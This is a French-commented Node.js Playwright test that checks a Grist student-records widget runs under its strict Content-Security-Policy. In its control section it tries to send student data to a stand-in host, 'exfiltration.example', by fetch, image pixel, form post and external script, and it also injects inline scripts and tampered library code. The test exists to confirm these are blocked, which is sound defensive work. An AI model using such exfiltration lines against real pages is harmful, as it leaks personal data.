// Essai dans un vrai navigateur (Chromium, Playwright) de la page installée par adresse (index.html), avec sa Content-Security-Policy (alpha 0.73.5)
// P125 (alpha 0.73.11) : index.html est ouverte à sa vraie adresse publiée (ADRESSE_PUBLIQUE_LIB du module 14, sans « lib/ » :
// https://juliancoline.github.io/IBR/), avec sa vraie politique, qui n'autorise plus 'self' mais les seuls dossiers du widget ; Playwright répond
// à la place de GitHub Pages avec les fichiers du dépôt (seulement index.html, dist/ et lib/, sous le chemin /IBR/) : rien ne sort du poste.
// dist/index.html (politique avec 'self', pour les essais sur le poste) est servi par un petit serveur local. L'API de Grist (https://docs.getgrist.com/grist-plugin-api.js)
// est remplacée par un faux grist dont chaque appel (listTables, fetchTable, applyUserActions) est traité dans node par le faux Grist du banc (banc/banc.js),
// sur le jeu de données de banc/donnees/. Toute autre adresse extérieure est refusée et notée.
// Parcours : accueil, fiche élève et son PDF, effectif (PDF jsPDF + autoTable, CSV), export Excel (SheetJS), modèles de documents (aperçu pdf.js) ;
// puis dist/index.html ; puis des fichiers de lib/ modifiés d'un octet (refusés par leur empreinte) ; puis des contrôles qui DOIVENT être bloqués
// par la politique (script en ligne, gestionnaire onerror, envoi de données vers un autre site, image d'un autre site ; P125 : script, module et
// fetch servis par le même site hors des dossiers /IBR/dist/ et /IBR/lib/, alors que le même fichier servi dans /IBR/lib/ s'exécute).
// Attendu : zéro violation de la politique pendant le parcours, aucune requête hors du serveur local et du faux grist.
// Usage : node construire.js && node banc/navigateur_csp.js [racine du dépôt]      (Playwright et Chromium doivent être installés sur le poste)
const path = require('path'), fs = require('fs'), http = require('http');
const RACINE = path.resolve(process.argv[2] || path.join(__dirname, '..'));
let chromium; try { ({ chromium } = require('playwright')); } catch (e) { console.log('⚠ Playwright n’est pas installé sur ce poste : essai dans le navigateur non lancé (npm install --no-save playwright, puis npx playwright install chromium).'); process.exit(0); }
const { creer, sleep } = require(path.join(RACINE, 'banc', 'banc.js'));
const { js, html } = require(path.join(RACINE, 'banc', 'fichiers.js'));
const SOURCE = 'Demarche_143979_champs';
const TYPES = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.woff2': 'font/woff2', '.ttf': 'font/ttf', '.txt': 'text/plain; charset=utf-8', '.md': 'text/plain; charset=utf-8' };
// P125 : adresse publiée du widget (https://juliancoline.github.io/IBR/), tirée du code construit comme le fait construire.js
const PUBLIE = (/^const ADRESSE_PUBLIQUE_LIB = '(https:\/\/[^']+\/)lib\/';$/m.exec(js) || [])[1];
const ORIGINE_PUBLIEE = PUBLIE ? new URL(PUBLIE).origin : null, CHEMIN_PUBLIE = PUBLIE ? new URL(PUBLIE).pathname : null;
// Fichier du dépôt qui répond à une adresse (publiée ou du serveur local) : seulement index.html, dist/ et lib/, comme ce que GitHub Pages publie pour le widget
const fichierDuDepot = rel => { if (rel === '') rel = 'index.html'; const f = path.join(RACINE, rel);
  return f.startsWith(RACINE + path.sep) && /^(index\.html|dist\/[\w.-]+|lib\/[\w./-]+)$/.test(rel) && !rel.includes('..') && fs.existsSync(f) && !fs.statSync(f).isDirectory() ? f : null; };
const relatif = u => { const x = new URL(u), c = decodeURIComponent(x.pathname); return x.origin === ORIGINE_PUBLIEE && c.startsWith(CHEMIN_PUBLIE) ? c.slice(CHEMIN_PUBLIE.length) : c.replace(/^\//, ''); };
const resultats = []; const verifier = (ok, m) => { resultats.push(ok); console.log(ok ? '  ✓' : '  ✗', m); };
const titre = t => console.log(`\n■ ${t}`);

// Serveur local : la racine du dépôt, limitée à ce que GitHub Pages publie pour le widget
const servir = () => new Promise(ok => { const s = http.createServer((q, r) => {
  let u; try { u = decodeURIComponent(new URL(q.url, 'http://x').pathname); } catch (e) { r.writeHead(400); return r.end(); }
  const f = fichierDuDepot(u.replace(/^\//, ''));
  if (!f) { r.writeHead(404); return r.end(); }
  r.writeHead(200, { 'Content-Type': TYPES[path.extname(f)] || 'application/octet-stream', 'Access-Control-Allow-Origin': '*', 'Cache-Control': 'no-store' }); fs.createReadStream(f).pipe(r);
}).listen(0, '127.0.0.1', () => ok(s)); });

// Faux grist servi à l'adresse de l'API de Grist : chaque appel passe à node (window.__gristBanc, fonction exposée par Playwright)
const FAUX_GRIST = `eval('window.__evalGrist = 1');   // la vraie API de Grist passe par eval() : la politique doit le permettre (panne des 0.73.5 et 0.73.6)
(function () {
  const appel = (m, a) => window.__gristBanc(m, a); let recus = null;
  window.grist = { ready() {}, onRecords(f) { recus = f; }, onRecord() {}, onOptions() {}, setCursorPos: async () => {},
    fetchSelectedTable: () => appel('fetchTable', [${JSON.stringify(SOURCE)}]),
    docApi: { listTables: () => appel('listTables', []), fetchTable: t => appel('fetchTable', [t]), applyUserActions: l => appel('applyUserActions', [l]) },
    __envoyer: async () => { const t = await appel('fetchTable', [${JSON.stringify(SOURCE)}]); await recus(t.id.map((_, i) => Object.fromEntries(Object.keys(t).map(k => [k, t[k][i]])))); } };
})();`;

async function nouvellePage(nav, base, { routes = [] } = {}) {
  const E = creer({ js, html });   // faux Grist du banc (formules, actions), un par page
  const ctx = await nav.newContext({ acceptDownloads: true });
  const suivi = { requetes: [], refusees: [], console: [], telechargements: [], E };
  ctx.on('request', q => suivi.requetes.push(q.url()));
  // toute adresse hors du serveur local et de l'API de Grist : refusée et notée (rien ne sort du poste)
  await ctx.route(u => !u.href.startsWith(base) && u.href !== 'https://docs.getgrist.com/grist-plugin-api.js', r => { suivi.refusees.push(r.request().url()); return r.abort(); });
  await ctx.route('https://docs.getgrist.com/grist-plugin-api.js', r => r.fulfill({ status: 200, contentType: 'text/javascript', body: FAUX_GRIST }));
  // P125 : à l'adresse publiée, Playwright répond comme GitHub Pages avec les fichiers du dépôt (même en-têtes que le serveur local)
  if (base === PUBLIE) await ctx.route(u => u.href.startsWith(PUBLIE), r => {
    const f = fichierDuDepot(relatif(r.request().url())); if (!f) return r.fulfill({ status: 404, body: '' });
    return r.fulfill({ status: 200, body: fs.readFileSync(f), headers: { 'Content-Type': TYPES[path.extname(f)] || 'application/octet-stream', 'Access-Control-Allow-Origin': '*', 'Cache-Control': 'no-store' } }); });
  for (const [motif, f] of routes) await ctx.route(motif, f);
  await ctx.exposeFunction('__gristBanc', (m, a) => E.w.grist.docApi[m](...a));
  // violations de la politique : notées dès le début de la page
  await ctx.addInitScript(() => { window.__violations = []; document.addEventListener('securitypolicyviolation', e => window.__violations.push({ directive: e.effectiveDirective, bloque: e.blockedURI, fichier: (e.sourceFile || '').replace(/\?.*/, ''), ligne: e.lineNumber, extrait: e.sample })); });
  const page = await ctx.newPage();
  page.on('console', m => suivi.console.push(`${m.type()}: ${m.text()}`)); page.on('pageerror', e => suivi.console.push(`pageerror: ${e.message}`));
  page.on('download', d => suivi.telechargements.push(d));
  return { ctx, page, suivi };
}
const violations = page => page.evaluate(() => window.__violations.slice());
const erreurAffichee = page => page.evaluate(() => { const e = document.querySelector('#erreur'); return e && e.style.display !== 'none' ? e.textContent.trim() : ''; });
const consoleCSP = suivi => suivi.console.filter(m => /Content Security Policy|Refused to/i.test(m));
async function telecharger(page, suivi, action, delai = 30000) {
  const n = suivi.telechargements.length; await action();
  for (let t = 0; t < delai && suivi.telechargements.length === n; t += 100) await sleep(100);
  const d = suivi.telechargements[n]; if (!d) return null;
  const f = await d.path(); return { nom: d.suggestedFilename(), octets: f ? fs.readFileSync(f) : Buffer.alloc(0) };
}
const attendre = async (page, fn, arg, delai = 20000) => { try { await page.waitForFunction(fn, arg, { timeout: delai }); return true; } catch (e) { return false; } };

async function demarrer(page, url) {
  await page.goto(url);
  const pret = await attendre(page, () => window.grist && window.grist.__envoyer && typeof S !== 'undefined');
  if (!pret) return false;
  await page.evaluate(() => window.grist.__envoyer());
  return attendre(page, () => S.pret && S.page === 'menu' && document.querySelector('#vue').textContent.length > 200);
}

(async () => {
  for (const f of ['index.html', 'dist/index.html', 'dist/widget_eleves_JS.js']) if (!fs.existsSync(path.join(RACINE, f))) { console.error(`${f} manque : lance d'abord node construire.js`); process.exit(2); }
  const CSP = (/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(fs.readFileSync(path.join(RACINE, 'index.html'), 'utf8')) || [])[1];
  console.log(`Politique lue dans index.html : ${CSP || 'AUCUNE'}`);
  if (!PUBLIE) { console.error('ADRESSE_PUBLIQUE_LIB introuvable dans dist/widget_eleves_JS.js : relance node construire.js'); process.exit(2); }
  const serveur = await servir(), local = `http://127.0.0.1:${serveur.address().port}/`, base = PUBLIE;
  const nav = await chromium.launch();
  try {
    // ---------- 1. Parcours complet sur index.html ----------
    titre(`index.html servie à son adresse publiée (${PUBLIE}) : parcours avec sa vraie Content-Security-Policy`);
    verifier(!!CSP && /default-src 'none'/.test(CSP) && /script-src[^;]*'unsafe-eval'/.test(CSP) && !/script-src[^;]*unsafe-inline/.test(CSP), 'index.html porte une politique stricte (default-src \'none\', pas de unsafe-inline pour les scripts, unsafe-eval pour l\'API de Grist)');
    verifier(!!CSP && !/'self'/.test(CSP) && new RegExp(`script-src ${PUBLIE}dist/ ${PUBLIE}lib/ `).test(CSP) && new RegExp(`connect-src ${PUBLIE}lib/(;|$)`).test(CSP) && new RegExp(`font-src ${PUBLIE}lib/(;|$)`).test(CSP),
      `P125 : plus de 'self' ; scripts limités à ${PUBLIE}dist/ et lib/, réseau et polices à lib/`);
    const { ctx, page, suivi } = await nouvellePage(nav, base);
    const ok = await demarrer(page, PUBLIE);   // l'adresse donnée à Grist
    const nb = await page.evaluate(() => typeof S !== 'undefined' && S.eleves ? S.eleves.length : 0);
    verifier(ok && nb > 0 && page.url() === PUBLIE, `accueil affiché avec les données du faux Grist (${nb} élèves), à l'adresse ${page.url()}`);
    const polA = await page.evaluate(async () => { await document.fonts.ready; return [...document.fonts].filter(f => f.status === 'loaded').map(f => f.family); });
    verifier(polA.length > 0, `polices de l'écran chargées de ${PUBLIE}lib/polices/ (font-src) : ${[...new Set(polA)].join(', ')}`);
    // fiche élève
    const nom = await page.evaluate(() => { const e = S.eleves.find(x => x[COL.nom]); ouvrirFiche(e.id); return String(e[COL.nom]).toUpperCase(); });
    const fiche = await attendre(page, () => !!document.querySelector('#fi-pdf'));
    const h1 = await page.evaluate(() => (document.querySelector('#vue h1') || {}).textContent || '');
    verifier(fiche && h1.toUpperCase().includes(nom), `fiche élève ouverte (${h1.replace(/\s+/g, ' ').trim().slice(0, 40)})`);
    const pdfFiche = await telecharger(page, suivi, () => page.click('#fi-pdf'));
    verifier(pdfFiche && pdfFiche.octets.slice(0, 5).toString() === '%PDF-' && pdfFiche.octets.length > 2000, `PDF de la fiche (jsPDF + autoTable chargés de lib/) : ${pdfFiche ? `${pdfFiche.octets.length} octets` : 'aucun téléchargement'}`);
    // effectif : PDF et CSV
    await page.evaluate(() => { S.modeEleves = 'effectifs'; S.classeListe = null; aller('eleves'); });
    await attendre(page, () => !!document.querySelector('#eff-pdf'));
    const pdfEff = await telecharger(page, suivi, () => page.click('#eff-pdf'));
    verifier(pdfEff && pdfEff.octets.slice(0, 5).toString() === '%PDF-', `PDF de l'effectif : ${pdfEff ? `${pdfEff.nom}, ${pdfEff.octets.length} octets` : 'aucun téléchargement'}`);
    const csv = await telecharger(page, suivi, () => page.click('#eff-csv'));
    const texteCsv = csv ? csv.octets.toString('utf8') : '';
    verifier(csv && texteCsv.charCodeAt(0) === 0xFEFF && texteCsv.includes(';') && texteCsv.includes('\r\n'), `CSV de l'effectif : ${csv ? `${csv.nom}, ${csv.octets.length} octets` : 'aucun téléchargement'}`);
    // Excel (SheetJS chargé de lib/ au premier export)
    const xlsx = await telecharger(page, suivi, () => page.evaluate(() => { excelTableau({ id: 0, nom: 'Essai navigateur', sources: [], colonnes: [{ id: 'c1', nom: 'Remarque', type: 'texte' }], classes: [], regimes: [] }); }));
    verifier(xlsx && xlsx.octets.slice(0, 2).toString() === 'PK', `classeur Excel écrit : ${xlsx ? `${xlsx.nom}, ${xlsx.octets.length} octets` : 'aucun téléchargement'}`);
    // P120 (alpha 0.73.11) : PDF avec des noms étrangers (inventés) : la police complète est lue dans lib/ par fetch, vérifiée par son empreinte
    const ETRANGERS = [['DVOŘÁK', 'Michał'], ['ΠΑΠΑΔΟΠΟΥΛΟΥ', 'Ελένη'], ['ИВАНОВА', 'Наталья'], ['ŁUKASZ', 'Đorđe']];
    const pdfNoms = await telecharger(page, suivi, () => page.evaluate(n => { exporterPDF({ nom: 'Essai police complète', titre: 'Essai police complète', entetes: ['Nom', 'Prénom'], lignes: n }); }, ETRANGERS));
    const policesLues = suivi.requetes.filter(u => /lib\/polices\/noto-sans\/[^/]+\/NotoSans-[\w]+\.ttf$/.test(u));
    verifier(pdfNoms && /\/FontName \/NotoSans/.test(pdfNoms.octets.toString('latin1')) && policesLues.length === 4 && await page.evaluate(() => _policePDF.prete),
      `PDF avec « DVOŘÁK Michał », « Ελένη », « Наталья », « Đorđe » : police complète lue de lib/ (${policesLues.length} fichiers, empreinte acceptée, connect-src) et intégrée au PDF (${pdfNoms ? pdfNoms.octets.length : 0} octets)`);
    // Modèles de documents : aperçu dessiné par pdf.js (module ES, worker lancé depuis une adresse blob:)
    await page.evaluate(() => { S.modOnglet = 'documents'; S.modOuvert = 'effectifs'; aller('modeles'); });
    const apercu = await attendre(page, () => { const c = document.querySelector('#mod-pages canvas'); return c && c.width > 100; }, null, 40000);
    const encre = apercu ? await page.evaluate(() => { const c = document.querySelector('#mod-pages canvas'), p = c.getContext('2d').getImageData(0, 0, c.width, c.height).data; let n = 0; for (let i = 0; i < p.length; i += 4) if (p[i + 3] > 0 && (p[i] < 200 || p[i + 1] < 200 || p[i + 2] < 200)) n++; return { n, l: c.width, h: c.height }; }) : { n: 0 };
    const texteApercu = await page.evaluate(() => (document.querySelector('#mod-pages') || {}).textContent || '');
    verifier(apercu && encre.n > 2000, `aperçu pdf.js dessiné dans Modèles de documents (page de ${encre.l}×${encre.h}, ${encre.n} pixels non blancs${apercu ? '' : ` ; ${texteApercu.trim().slice(0, 120)}`})`);
    const exemple = await telecharger(page, suivi, () => page.click('#mod-apercu'));
    verifier(exemple && exemple.octets.slice(0, 5).toString() === '%PDF-', `« Télécharger l’exemple » : ${exemple ? `${exemple.octets.length} octets` : 'aucun téléchargement'}`);
    // second aperçu : même worker
    await page.evaluate(() => { S.modOuvert = 'fiche-eleve'; aller('modeles'); });
    await sleep(300);
    const apercu2 = await attendre(page, () => { const c = document.querySelector('#mod-pages canvas'); return c && c.width > 100 && S.modOuvert === 'fiche-eleve'; }, null, 40000);
    verifier(apercu2, 'second aperçu (fiche élève) dessiné');
    const err = await erreurAffichee(page);
    verifier(!err, `aucune erreur affichée par le widget${err ? ` : ${err.slice(0, 200)}` : ''}`);
    const v1 = await violations(page);
    verifier(v1.length === 0 && consoleCSP(suivi).length === 0, `aucune violation de la politique pendant le parcours${v1.length ? ' : ' + JSON.stringify(v1.slice(0, 5)) : ''}${consoleCSP(suivi).length ? ' · console : ' + consoleCSP(suivi).slice(0, 3).join(' | ') : ''}`);
    const hors = suivi.requetes.filter(u => !u.startsWith(base) && u !== 'https://docs.getgrist.com/grist-plugin-api.js' && !/^(blob|data):/.test(u));
    verifier(hors.length === 0 && suivi.refusees.length === 0, `aucune requête hors des dossiers du widget et de l'API de Grist${hors.length ? ' : ' + hors.slice(0, 5).join(', ') : ''}`);
    const horsDossiers = suivi.requetes.filter(u => u.startsWith(base) && !/^(dist|lib)\//.test(relatif(u)) && relatif(u) !== '');
    verifier(!horsDossiers.length, `toutes les requêtes du widget vont à ${PUBLIE} (la page), dist/ ou lib/${horsDossiers.length ? ' : ' + horsDossiers.slice(0, 5).join(', ') : ''}`);
    const libs = [...new Set(suivi.requetes.filter(u => u.startsWith(base + 'lib/')).map(u => u.slice(base.length).replace(/\?.*/, '')))].sort();
    verifier(['lib/jspdf/4.2.1/jspdf.umd.min.js', 'lib/jspdf-autotable/5.0.9/jspdf.plugin.autotable.min.js', 'lib/xlsx/0.18.5/xlsx.full.min.js', 'lib/pdfjs/6.5.438/pdf.min.js', 'lib/pdfjs/6.5.438/pdf.worker.min.js'].every(l => libs.includes(l)), `les cinq bibliothèques chargées de lib/ avec leur empreinte acceptée (${libs.filter(l => !/polices/.test(l)).length} fichiers, ${libs.filter(l => /polices/.test(l)).length} polices)`);
    verifier(suivi.requetes.filter(u => /pdf\.worker/.test(u)).length === 1, 'worker de pdf.js téléchargé une seule fois');
    const travailleurs = page.workers().map(w => w.url());
    verifier(travailleurs.some(u => u.startsWith('blob:')), `pdf.js travaille dans un vrai worker lancé depuis une adresse blob: (worker-src blob:), pas dans la page (${travailleurs.length} worker)`);
    const erreursConsole = suivi.console.filter(m => /^(error|pageerror)/.test(m) && !/Action non aboutie/.test(m));
    if (erreursConsole.length) console.log('   console :', erreursConsole.slice(0, 6).join(' || ').slice(0, 800));
    verifier(erreursConsole.length === 0, `console sans erreur (${erreursConsole.length})`);

    // ---------- 2. Contrôles : ce que la politique doit bloquer ----------
    titre('contrôles : la politique bloque bien');
    const ctl = await page.evaluate(async () => {
      const r = {}; const n0 = window.__violations.length;
      try { await fetch('https://exfiltration.example/vol?donnees=eleves', { mode: 'no-cors' }); r.fetch = 'parti'; } catch (e) { r.fetch = 'bloqué'; }
      const img = new Image(); img.src = 'https://exfiltration.example/pixel.png?donnees=eleves';
      document.body.insertAdjacentHTML('beforeend', '<img src="data:," alt="" onerror="window.__gestionnaire = 1" style="display:none">');
      const s = document.createElement('script'); s.textContent = 'window.__enLigne = 1'; document.head.appendChild(s);
      const f = document.createElement('form'); f.action = 'https://exfiltration.example/formulaire'; f.method = 'post'; document.body.appendChild(f);
      let soumis = true; f.addEventListener('submit', ev => { soumis = ev.defaultPrevented ? false : soumis; }); f.requestSubmit(); f.remove();
      try { setTimeout('window.__chaine = 1', 0); } catch (e) { /* bloqué */ }
      const ex = document.createElement('script'); ex.src = 'https://exfiltration.example/script.js'; document.head.appendChild(ex);
      await new Promise(ok => setTimeout(ok, 600));
      r.gestionnaire = window.__gestionnaire === 1; r.enLigne = window.__enLigne === 1; r.chaine = window.__chaine === 1; r.formulaireArreteParWidget = !soumis;
      r.directives = [...new Set(window.__violations.slice(n0).map(v => v.directive))].sort();
      return r; });
    verifier(ctl.fetch === 'bloqué', `envoi de données vers un autre site par fetch : ${ctl.fetch}`);
    verifier(!ctl.enLigne && !ctl.gestionnaire, `script en ligne, gestionnaire onerror="…" : aucun exécuté`);
    verifier(['connect-src', 'img-src', 'script-src-attr', 'script-src-elem'].every(d => ctl.directives.includes(d)), `violations attendues signalées par le navigateur (${ctl.directives.join(', ')})`);
    // Playwright annonce aussi les requêtes que la politique bloque ; seules celles qui atteignent le réseau passent par la route qui refuse tout site extérieur
    verifier(!suivi.refusees.some(u => /exfiltration\.example/.test(u)), `aucune requête n’a atteint le réseau vers le site extérieur (bloquées avant : ${suivi.requetes.filter(u => /exfiltration/.test(u)).length})`);
    await ctx.close();

    // ---------- 2 bis. P125 : même site, hors des dossiers du widget ----------
    titre(`P125 : script servi par ${ORIGINE_PUBLIEE} hors de ${CHEMIN_PUBLIE}dist/ et ${CHEMIN_PUBLIE}lib/ : refusé`);
    { // le même petit script est servi à cinq adresses du même site ; s'il s'exécute, il le note dans window.__piege
      const PIEGE = n => `window.__piege = (window.__piege || []).concat(${JSON.stringify(n)});`, atteintes = [];
      const ADRESSES = { lib: `${PUBLIE}lib/essai-csp/piege.js`, autreSite: `${ORIGINE_PUBLIEE}/autre-site/piege.js`, racine: `${ORIGINE_PUBLIEE}/piege.js`,
        depot: `${PUBLIE}banc/piege.js`, voisin: `${PUBLIE.replace(/\/$/, '')}-copie/lib/piege.js`, module: `${ORIGINE_PUBLIEE}/autre-site/module.js` };
      const c = await nouvellePage(nav, base, { routes: Object.entries(ADRESSES).map(([n, u]) => [u, r => { atteintes.push(n); return r.fulfill({ status: 200, contentType: 'text/javascript', headers: { 'Access-Control-Allow-Origin': '*' }, body: PIEGE(n) }); }]) });
      await demarrer(c.page, base);
      const r = await c.page.evaluate(async A => {
        const n0 = window.__violations.length, poser = u => new Promise(ok => { const s = document.createElement('script'); s.src = u; s.onload = () => ok('chargé'); s.onerror = () => ok('refusé'); document.head.appendChild(s); });
        const res = {}; for (const k of ['lib', 'autreSite', 'racine', 'depot', 'voisin']) res[k] = await poser(A[k]);
        try { await import(A.module); res.module = 'chargé'; } catch (e) { res.module = 'refusé'; }
        try { await fetch(A.autreSite.replace('piege.js', 'donnees.json')); res.fetchSite = 'parti'; } catch (e) { res.fetchSite = 'bloqué'; }
        try { await fetch(document.querySelector('script[src*="widget_eleves_JS"]').src); res.fetchDist = 'parti'; } catch (e) { res.fetchDist = 'bloqué'; }
        await new Promise(ok => setTimeout(ok, 300));
        return { res, executes: window.__piege || [], violations: window.__violations.slice(n0).map(v => `${v.directive} ${v.bloque}`) }; }, ADRESSES);
      verifier(r.res.lib === 'chargé' && r.executes.includes('lib') && atteintes.includes('lib'), `témoin : le même script servi dans ${CHEMIN_PUBLIE}lib/ est chargé et exécuté (la route répond bien)`, JSON.stringify(r));
      for (const [k, l] of [['autreSite', 'd’un autre site du même compte (/autre-site/)'], ['racine', 'à la racine du compte (/piege.js)'], ['depot', `d’un dossier du dépôt hors dist/ et lib/ (${CHEMIN_PUBLIE}banc/)`], ['voisin', `d’un dossier voisin au nom proche (${CHEMIN_PUBLIE.replace(/\/$/, '')}-copie/lib/)`]])
        verifier(r.res[k] === 'refusé' && !r.executes.includes(k) && !atteintes.includes(k) && r.violations.some(v => v.startsWith('script-src-elem ' + ADRESSES[k])), `script ${l} : refusé par script-src avant toute requête`, JSON.stringify(r));
      verifier(r.res.module === 'refusé' && !r.executes.includes('module') && !atteintes.includes('module'), 'module ES importé d’un autre site du même compte : refusé', JSON.stringify(r));
      verifier(r.res.fetchSite === 'bloqué' && r.res.fetchDist === 'bloqué' && r.violations.filter(v => v.startsWith('connect-src')).length === 2, `fetch vers un autre site du même compte et vers ${CHEMIN_PUBLIE}dist/ : bloqués (connect-src limité à lib/)`, JSON.stringify(r));
      await c.ctx.close(); }

    // ---------- 2 ter. Relecture (alpha 0.73.11) : adresse d'ouverture d'une autre casse ----------
    // La politique compare les chemins à la lettre. GitHub Pages sert peut-être le site de projet quelle que soit la casse du nom du dépôt (…/ibr/) :
    // la route le simule ici. index.html désigne le widget et les polices par leur adresse complète : tout doit venir de /IBR/dist/ et /IBR/lib/.
    titre(`adresse d'ouverture d'une autre casse (${CHEMIN_PUBLIE.toLowerCase()}) : le widget démarre quand même`);
    { const CASSE = ORIGINE_PUBLIEE + CHEMIN_PUBLIE.toLowerCase();
      const servirCasse = r => { const c = decodeURIComponent(new URL(r.request().url()).pathname).slice(CHEMIN_PUBLIE.length), f = fichierDuDepot(c);
        return f ? r.fulfill({ status: 200, body: fs.readFileSync(f), headers: { 'Content-Type': TYPES[path.extname(f)] || 'application/octet-stream', 'Access-Control-Allow-Origin': '*', 'Cache-Control': 'no-store' } }) : r.fulfill({ status: 404, body: '' }); };
      const c = await nouvellePage(nav, base, { routes: [[u => u.href.startsWith(CASSE), servirCasse]] });
      const okC = await demarrer(c.page, CASSE);
      const pdfC = okC ? await telecharger(c.page, c.suivi, () => c.page.evaluate(n => { exporterPDF({ nom: 'Essai casse', titre: 'Essai', entetes: ['Nom'], lignes: n }); }, [['DVOŘÁK Michał']])) : null;
      const polC = await c.page.evaluate(async () => { await document.fonts.ready; return [...document.fonts].filter(f => f.status === 'loaded').length; });
      const vC = await violations(c.page), horsC = c.suivi.requetes.filter(u => u.startsWith(CASSE) && u !== CASSE);
      verifier(okC && polC > 0 && pdfC && /\/FontName \/NotoSans/.test(pdfC.octets.toString('latin1')) && !vC.length && !consoleCSP(c.suivi).length && !horsC.length && !c.suivi.refusees.length,
        `page ouverte à ${CASSE} : accueil, ${polC} polices, PDF avec la police complète, zéro violation ; widget, bibliothèques et polices lus à ${PUBLIE} (adresses complètes)${vC.length ? ' : ' + JSON.stringify(vC.slice(0, 3)) : ''}${horsC.length ? ' · lus à l’autre casse : ' + horsC.slice(0, 3).join(', ') : ''}`);
      await c.ctx.close(); }

    // ---------- 3. dist/index.html ----------
    titre('dist/index.html (essai sur le poste, politique avec \'self\') servie par un serveur local');
    const cspLocale = (/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(fs.readFileSync(path.join(RACINE, 'dist', 'index.html'), 'utf8')) || [])[1] || '';
    verifier(/script-src 'self' /.test(cspLocale) && /connect-src 'self'/.test(cspLocale) && !cspLocale.includes(PUBLIE), `politique locale : 'self' à la place des dossiers publiés (${local})`);
    const b = await nouvellePage(nav, local);
    const okB = await demarrer(b.page, local + 'dist/index.html');
    const polB = await b.page.evaluate(async () => { await document.fonts.ready; return [...document.fonts].filter(f => f.status === 'loaded').map(f => f.family); });
    const vB = await violations(b.page);
    verifier(okB && polB.length > 0, `accueil affiché, polices de ../lib/ chargées (${[...new Set(polB)].join(', ')})`);
    verifier(vB.length === 0 && consoleCSP(b.suivi).length === 0 && b.suivi.refusees.length === 0, `aucune violation ni requête extérieure${vB.length ? ' : ' + JSON.stringify(vB.slice(0, 3)) : ''}`);
    await b.ctx.close();

    // ---------- 4. Fichiers de lib/ modifiés d'un octet : refusés par leur empreinte ----------
    titre('fichiers de lib/ altérés');
    const altere = cible => async r => { const u = new URL(r.request().url()), f = fichierDuDepot(relatif(u.href)); let o = fs.readFileSync(f); if (cible.test(u.pathname)) o = Buffer.concat([o, Buffer.from('\n;window.ALTERE = 1;')]); return r.fulfill({ status: 200, body: o, headers: { 'Content-Type': 'text/javascript', 'Access-Control-Allow-Origin': '*' } }); };
    for (const [nomLib, cible, essai] of [
      ['jsPDF', /jspdf\.umd/, async p => p.evaluate(async () => { try { await chargerJsPDF(); return 'accepté'; } catch (e) { return 'refusé : ' + e.message; } })],
      ['SheetJS', /xlsx\.full/, async p => p.evaluate(async () => { try { await chargerLib('xlsx/0.18.5/xlsx.full.min.js'); return 'accepté'; } catch (e) { return 'refusé : ' + e.message; } })],
      ['pdf.js', /pdfjs\/[^/]+\/pdf\.min/, async p => p.evaluate(async () => { try { await chargerPdfJs(); return 'accepté'; } catch (e) { return 'refusé : ' + e.message; } })],
      ['worker de pdf.js', /pdf\.worker/, async p => p.evaluate(async () => { try { await chargerPdfJs(); return 'accepté'; } catch (e) { return 'refusé : ' + e.message; } })]]) {
      const a = await nouvellePage(nav, base, { routes: [[base + 'lib/**/*.js', altere(cible)]] });
      await demarrer(a.page, base);
      const r = await essai(a.page), execute = await a.page.evaluate(() => window.ALTERE === 1), vA = await violations(a.page);
      verifier(/^refusé/.test(r) && !execute, `${nomLib} modifié : ${r.slice(0, 140)}${execute ? ' · CODE MODIFIÉ EXÉCUTÉ' : ''}`);
      if (vA.length) console.log('   violations :', JSON.stringify(vA.slice(0, 3)));
      await a.ctx.close();
    }
    // P120 : police complète modifiée d'un octet : refusée ; le PDF sort quand même, avec les formes simples (comme avant)
    { const a = await nouvellePage(nav, base, { routes: [[base + 'lib/polices/noto-sans/**', async r => { const f = fichierDuDepot(relatif(r.request().url()));
        return r.fulfill({ status: 200, body: Buffer.concat([fs.readFileSync(f), Buffer.from([0])]), headers: { 'Content-Type': 'font/ttf', 'Access-Control-Allow-Origin': '*' } }); }]] });
      await demarrer(a.page, base);
      const pdf = await telecharger(a.page, a.suivi, () => a.page.evaluate(() => { exporterPDF({ nom: 'Essai police modifiée', titre: 'Essai', entetes: ['Nom'], lignes: [['DVOŘÁK Michał']] }); }));
      const pret = await a.page.evaluate(() => _policePDF.prete), t = pdf ? pdf.octets.toString('latin1') : '';
      verifier(pdf && !pret && !/\/FontName \/NotoSans/.test(t) && /DVOR\\?\S*K Michal/.test(t), `police complète modifiée : refusée par son empreinte, PDF édité avec les formes simples (« DVORÁK Michal »)${pdf ? '' : ' · aucun PDF'}`);
      await a.ctx.close(); }
  } finally { await nav.close(); serveur.close(); }
  const ko = resultats.filter(x => !x).length;
  console.log(`\n${resultats.length - ko} vérifications réussies, ${ko} en échec`);
  process.exit(ko ? 1 : 0);
})().catch(e => { console.log('ÉCHEC', e.stack); process.exit(1); });
